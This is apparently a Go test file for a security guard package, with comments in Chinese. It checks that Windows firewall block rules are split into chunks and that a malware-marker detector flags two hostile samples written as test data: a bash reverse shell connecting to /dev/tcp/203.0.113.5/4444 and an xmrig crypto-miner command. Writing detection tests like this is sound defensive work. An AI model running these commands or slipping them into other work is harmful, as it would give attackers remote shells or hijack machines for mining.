package guard

import (
	"context"
	"fmt"
	"strings"
	"testing"
)

func TestWinFWBackendAndYARALiteMarkers(t *testing.T) {
	var ran []string
	runner := func(ctx context.Context, stdin string, name string, args ...string) (string, error) {
		line := name + " " + strings.Join(args, " ")
		ran = append(ran, line)
		if strings.Contains(line, "show rule") {
			return "Rule Name: NETSA-Block-v4-1\nRule Name: OtherRule\n", nil
		}
		return "Ok.\n", nil
	}
	w := &WinFW{Run: runner}
	// 生成 205 个 IPv4 + 1 个 IPv6，验证每 200 条自动分片
	v4 := make([]string, 205)
	for i := range v4 {
		v4[i] = fmt.Sprintf("198.51.100.%d", i%250+1)
	}
	if err := w.Apply(context.Background(), v4, []string{"2001:db8::1"}); err != nil {
		t.Fatalf("WinFW Apply 失败: %v", err)
	}
	var delOld, addV4_1, addV4_2, addV6 bool
	for _, c := range ran {
		if strings.Contains(c, "delete rule name=NETSA-Block-v4-1") {
			delOld = true
		}
		if strings.Contains(c, "add rule name=NETSA-Block-v4-1") {
			addV4_1 = true
		}
		if strings.Contains(c, "add rule name=NETSA-Block-v4-2") {
			addV4_2 = true
		}
		if strings.Contains(c, "add rule name=NETSA-Block-v6-1") {
			addV6 = true
		}
	}
	if !delOld || !addV4_1 || !addV4_2 || !addV6 {
		t.Fatalf("WinFW 命令分片与清理不符合预期: %v", ran)
	}

	// 验证 YARA-Lite 增强特征（反弹 Shell + 挖矿木马脚本）
	ms1 := Markers([]byte(`#!/bin/bash
bash -i >& /dev/tcp/203.0.113.5/4444 0>&1`))
	if len(ms1) == 0 {
		t.Fatalf("应识别反弹 Shell 脚本特征")
	}
	ms2 := Markers([]byte(`xmrig --url stratum+tcp://pool.minexmr.com:4444 --donate-level 1`))
	if len(ms2) == 0 {
		t.Fatalf("应识别挖矿木马脚本特征")
	}
}
